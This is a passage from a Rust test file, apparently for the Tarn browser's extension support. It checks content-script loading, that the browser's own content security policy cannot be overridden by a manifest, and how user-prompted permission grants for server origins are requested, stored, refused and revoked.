        "content_scripts": [{"matches": ["*://*.shop.test/*"], "js": ["c.js"], "world": "MAIN", "run_at": "document_start"}, {"matches": ["*://*.shop.test/*"], "js": ["f.js"]}],
        "web_accessible_resources": [{"resources": ["c.js"], "matches": ["<all_urls>"]}],
        "content_security_policy": {"extension_pages": "script-src 'self' 'unsafe-eval'"},
    }));
    assert!(package.scripts.scripts[0].js.is_empty() && package.scripts.scripts[0].css.is_empty(), "a MAIN-world script is never read into a world");
    let (frame, top) = (url("https://www.shop.test/"), url("https://www.shop.test/"));
    let run = frame_decision(&package, &NORMAL, &FrameNav { url: &frame, top: &top, main_frame: true }, |_| Access::Granted).run;
    assert_eq!(run, [1]);
    assert!(package.scripts.bootstrap.contains(r#""fontSettings":true"#));
    assert_eq!(package.manifest.consent().0, ["declarativeNetRequest", "offscreen"], "offscreen is listed with its switch; userScripts grants nothing");
    let resolver = Resolver::default();
    package.serve(&resolver);
    let handler = resolver.handler();
    let page = handler(&package.url("c.js").unwrap());
    assert_eq!(page.csp, Some(resources::PAGE_CSP), "the manifest's policy never replaces Tarn's");
}

#[test]
fn pages_ask_the_user_for_servers_and_hold_only_what_was_granted() {
    let mut w = world(json!({"host_permissions": ["https://vault.test/*", "http://*.lan/*"], "action": {"default_popup": "popup.html"}}));
    let now = Instant::now();
    let profile = w.router_profile();
    let popup = From::Page(PageKind::Popup);
    let reply = |out: &[Out]| posts(out).first().map(|(_, v)| v.clone()).unwrap_or(Value::Null);
    let ask = |origins: Value| json!({"id": 1, "call": "permissions.request", "args": [{"origins": origins}]});
    assert_eq!(w.call("permissions.getAll", json!([]), now)["result"], json!({"permissions": [], "origins": []}));
    assert!(w.call("permissions.request", json!([{"origins": ["https://vault.test:8443/*"]}]), now)["error"].as_str().unwrap().contains("user gesture"));
    for bad in [json!(["https://other.test/*"]), json!(["<all_urls>"]), json!(["https://*.test/*"]), json!("https://vault.test/*")] {
        assert!(reply(&w.send(popup, ask(bad.clone()), now))["error"].is_string(), "{bad}");
    }
    for permissions in [json!(["tabs"]), json!("tabs"), json!({})] {
        assert!(reply(&w.send(popup, json!({"id": 1, "call": "permissions.request", "args": [{"permissions": permissions}]}), now))["error"].is_string());
    }
    let options = From::Page(PageKind::Options);
    assert!(
        reply(&w.send(options, ask(json!(["https://vault.test/*"])), now))["error"].as_str().unwrap().contains("user gesture"),
        "an options page the background opened"
    );
    let out = w.send(popup, ask(json!(["https://vault.test:8443/*", "https://vault.test:8443"])), now);
    let Some(Out::AskServers { request, servers, .. }) = out.first() else { panic!("{out:?}") };
    assert_eq!(servers, &["https://vault.test:8443"]);
    let request = *request;
    assert!(reply(&w.send(popup, ask(json!(["http://nas.lan:5000/*"])), now))["error"].as_str().unwrap().contains("waiting"), "one request at a time");
    let answered = w.router.servers_answered(request, true, &w.store, now);
    assert_eq!(reply(&answered)["result"], true);
    assert!(answered.contains(&Out::ServersChanged(ID.into())));
    assert_eq!(w.store.extension_page_origins(profile, ID).unwrap(), ["https://vault.test:8443"]);
    assert!(w.router.servers_answered(request, true, &w.store, now).is_empty(), "an answer counts once");
    let out = w.send(popup, ask(json!(["https://vault.test/*"])), now);
    let Some(Out::AskServers { request, .. }) = out.first() else { panic!("{out:?}") };
    w.store.set_extension_page_origin(profile, ID, "https://vault.test", true).unwrap();
    let answered = w.router.servers_answered(*request, true, &w.store, now);
    assert_eq!(reply(&answered)["result"], true);
    assert!(!answered.contains(&Out::ServersChanged(ID.into())), "a server already stored is no change");
    w.store.set_extension_page_origin(profile, ID, "https://vault.test", false).unwrap();
    assert_eq!(w.call("permissions.contains", json!([{"origins": ["https://vault.test:8443/*"]}]), now)["result"], true);
    assert_eq!(w.call("permissions.contains", json!([{"origins": ["https://vault.test/*"]}]), now)["result"], false, "another port is another server");
    assert_eq!(w.call("permissions.getAll", json!([]), now)["result"]["origins"], json!(["https://vault.test:8443/*"]));
    assert!(
        w.send(popup, ask(json!(["https://vault.test:8443/*"])), now).iter().all(|o| !matches!(o, Out::AskServers { .. })),
        "a granted server is not asked for again"
    );
    let out = w.send(popup, ask(json!(["http://nas.lan:5000/*"])), now);
    let Some(Out::AskServers { request, .. }) = out.first() else { panic!("{out:?}") };
    assert_eq!(reply(&w.router.servers_answered(*request, false, &w.store, now))["result"], false);
    assert_eq!(w.store.extension_page_origins(profile, ID).unwrap(), ["https://vault.test:8443"], "a refusal stores nothing");
    assert!(reply(&w.send(popup, ask(json!(["http://nas.lan:5000/*"])), now))["error"].as_str().unwrap().contains("refused"), "no asking again right away");
    let removed = w.send(BACKGROUND, json!({"id": 2, "call": "permissions.remove", "args": [{"origins": ["https://vault.test:8443/*"]}]}), now);
    assert_eq!(reply(&removed)["result"], true);
    assert!(removed.contains(&Out::ServersChanged(ID.into())));
    assert!(w.store.extension_page_origins(profile, ID).unwrap().is_empty());
    assert!(reply(&w.send(CONTENT, json!({"id": 3, "call": "permissions.getAll", "args": []}), now))["error"].is_string(), "content scripts cannot ask");
    let granted_access = |_: &str, _: &str| Access::Granted;
    let private = Env { locked: &|_| false, tabs: &w.tabs, access: &granted_access, store: None, now };
    let sender = Sender { install_id: ID.into(), from: popup, origin: None };
    let out = w.router.handle(&sender, &ask(json!(["https://vault.test/*"])).to_string(), &private);
    assert!(reply(&out)["error"].as_str().unwrap().contains("private"));
    let later = now + std::time::Duration::from_secs(60);
    let locked = Env { locked: &|u| u.host_str() == Some("vault.test"), tabs: &w.tabs, access: &granted, store: Some(&w.store), now: later };
    let out = w.router.handle(&sender, &ask(json!(["https://vault.test/*"])).to_string(), &locked);
    assert!(reply(&out)["error"].as_str().unwrap().contains("Lockdown"));
    let out = w.send(popup, ask(json!(["http://nas.lan:5000/*"])), later);
    let Some(Out::AskServers { request, .. }) = out.first() else { panic!("{out:?}") };
    let request = *request;
    let removed = w.router.remove(ID, &Env { locked: &|_| false, tabs: &w.tabs, access: &granted, store: Some(&w.store), now });
    assert!(removed.contains(&Out::EndAskServers(request)), "the prompt of a removed install closes");
    assert!(w.router.servers_answered(request, true, &w.store, now).is_empty());
}
